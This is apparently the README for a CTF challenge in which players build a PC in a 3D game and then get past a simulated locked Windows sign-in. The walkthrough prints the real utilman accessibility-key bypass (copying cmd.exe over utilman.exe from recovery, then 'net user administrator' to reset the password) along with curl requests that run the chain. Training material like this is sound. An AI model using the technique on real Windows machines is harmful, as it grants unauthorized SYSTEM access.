# Gaming PC Workbench — Welcome Challenge

An interactive 3D "build a PC, then break into it" challenge. The player assembles
a gaming PC on a workbench, powers it on, and lands on a **locked Windows sign-in**
with no password. To reach the flag they have to pull off the classic **utilman
accessibility-key trick** — right there on the monitor screen.

- Pure client + a tiny Node server. **No build step, no dependencies, works offline.**
- 3D scene is [three.js](https://threejs.org/) vendored as a single minified bundle
  (`public/vendor/three.min.js`). 1 unit = 1 cm.
- The flag is **gated server-side** (see [Design](#design-why-the-flag-is-safe)).

---

## Hosting on Vercel (GDG WEEK CTF)

The hosted version runs on Vercel with no build step:

- `public/` is served as static files (`vercel.json` -> `outputDirectory`).
- `api/boot.js`, `api/recovery.js`, `api/system.js`, `api/login.js` and `api/download.js` are
  serverless functions that call the same logic as the local server (`lib/game.js`).
- `/download/next` is rewritten to `api/download.js`. `private/` is bundled into the functions
  (`includeFiles`) and is never served statically.
- Set **FLAG** in Vercel -> Project -> Settings -> Environment Variables. It is never committed.

## Run it

The flag is supplied with the `FLAG` environment variable — the server refuses to
start without it.

### Local (Node 20+)

```
node --env-file=.env dev-server.js
```

Open <http://localhost:8080>. `.env` holds `FLAG=...` for local testing only
(it is excluded from the Docker image by `.dockerignore`; if you track this repo
in git, add `.env` to a `.gitignore`).

Without `.env`:

```
FLAG='flag{your_flag_here}' node dev-server.js        # bash
$env:FLAG='flag{your_flag_here}'; node dev-server.js  # PowerShell
```

`PORT` defaults to `8080`.

### Docker (hosting)

```
docker build -t pc-workbench .
docker run --rm -p 8090:8080 -e 'FLAG=flag{your_flag_here}' pc-workbench
```

On a CTF platform, set `FLAG` as the per-instance environment variable — don't bake
it into the image.

---

## Intended solution

### 1. Build the PC

Drag the nine required parts into place (the decoys — webcam, speaker, etc. — stay on
the desk). Each has exactly one kind of valid slot:

| Part        | Slot                         |
|-------------|------------------------------|
| CPU         | `CPU`                        |
| CPU cooler  | `CPU`                        |
| RAM ×2      | two different `DIMM_*` slots |
| GPU         | a `PCIEX16_*` slot           |
| SSD (M.2)   | an `M2_*` slot               |
| PSU         | into the `CASE`              |
| Motherboard | into the `CASE`              |
| Power cord  | into the wall `SOCKET`       |

Press the case power button → the PC boots to a **locked sign-in** as `Administrator`.
You do not have the password.

### 2. Break in (the utilman trick)

All of the following happen on the monitor screen:

1. **Power → hold Shift and click Restart** → boots into the Recovery Environment (WinRE).
2. **Troubleshoot → Advanced options → Command Prompt.**
3. In the recovery console, replace the accessibility tool with a shell:
   ```
   copy c:\windows\system32\cmd.exe c:\windows\system32\utilman.exe
   ```
   Then `exit` to reboot back to the sign-in screen.
4. On the sign-in screen, click **Ease of Access** — it now launches a **SYSTEM** command
   prompt instead of the accessibility tools.
5. From the SYSTEM shell, grab the flag by either path:
   - **Read it directly:** `type c:\users\administrator\desktop\flag.txt`
   - **Reset the password and log in:** `net user administrator <newpass>`, then `exit`
     and sign in as Administrator with that password.

The flag appears in Notepad on the desktop and in the page's "Your flag" panel.

---

## Design: why the flag is safe

The flag is **never** returned for a finished build and is **never** present in the
client. The server is the authority. It issues HMAC-signed, stateless session tokens
(the signing key is derived from `FLAG`, so tokens are unforgeable and stable per
instance), and the flag is released only to a session the server itself has walked
through the escalation.

### API (all `POST`, JSON)

| Endpoint        | Body                          | Effect |
|-----------------|-------------------------------|--------|
| `/api/boot`     | `{build}`                     | A valid build → `{boots:true, session}` (a **locked** session). No flag. |
| `/api/recovery` | `{session, command}`          | WinRE console. The `copy …cmd.exe …utilman.exe` command returns a session with `utilman:true`. |
| `/api/system`   | `{session, command}`          | SYSTEM shell. **Requires `utilman:true`**, else `Access is denied.` `type …flag.txt` → flag. `net user administrator <pw>` records the reset password. |
| `/api/login`    | `{session, user, password}`   | Releases the flag only if the password matches one set via `net user`. |

### The exploit chain (also doable with `curl`)

```
# 1. Boot a complete build -> a LOCKED session (no flag)
curl -s -XPOST localhost:8080/api/boot -H 'Content-Type: application/json' \
  -d '{"build":{"cpu":"CPU","cooler":"CPU","ram1":"DIMM_A1","ram2":"DIMM_B1","gpu":"PCIEX16_1","ssd":"M2_1","psu":"CASE","board":"CASE","cord":"SOCKET"}}'

# 2. Replace utilman -> a SYSTEM session
curl -s -XPOST localhost:8080/api/recovery -H 'Content-Type: application/json' \
  -d '{"session":"<from step 1>","command":"copy c:\\windows\\system32\\cmd.exe c:\\windows\\system32\\utilman.exe"}'

# 3. Read the flag as SYSTEM
curl -s -XPOST localhost:8080/api/system -H 'Content-Type: application/json' \
  -d '{"session":"<from step 2>","command":"type c:\\users\\administrator\\desktop\\flag.txt"}'
```

### What is and isn't enforced

The recovery console *intentionally* lets you overwrite utilman — that is the
challenge's designed vulnerability, the same way a SQL-injection challenge intends you
to inject. What the server does **not** allow is a shortcut around it: there is no
"submit a finished build, get the flag" path, no flag in the client to extract, and
session tokens can't be forged. A solver — through the game UI or with raw requests —
must actually perform the escalation. (This closes the earlier OWASP **A04 Insecure
Design / CWE-602** issue where a single blind build POST leaked the flag.)

---

## Next challenge download (GDG CTF chain)

When the server releases the flag (`type flag.txt` as SYSTEM, or a sign-in with the reset
password) it also returns a signed `download` token. The desktop then shows
**The Matrix - Follow the White Rabbit.zip**, and the flag panel gets a *Download next
challenge* button. Both fetch `GET /download/next?t=<token>`, which serves
`private/The Matrix - Follow the White Rabbit.zip` and answers 403 without a valid token.
`private/` is never served as a static file. The zip is locked with this challenge's flag.
Deploy with the `private/` folder (the Dockerfile copies it). Without it the server still
runs, but the download is disabled.

## Files

```
server.js              Static server + the four gated API endpoints
public/index.html      Page shell + loader
public/style.css       Styling
public/js/main.js       3D scene, drag/assembly, boot flow, server calls
public/js/monitor.js    The locked-Windows puzzle on the monitor screen
public/js/parts.js      Shared part/slot definitions and geometry helpers
public/js/workbench.js  Scene layout (case, board, desk, decoys)
public/js/*.js          Part-geometry modules: case, motherboard, processor,
                        components, cables, rgb, lamp
public/vendor/three.min.js   three.js bundle
Dockerfile             Container image (expects FLAG at runtime)
.env                   FLAG for local testing (not shipped in the image)
```
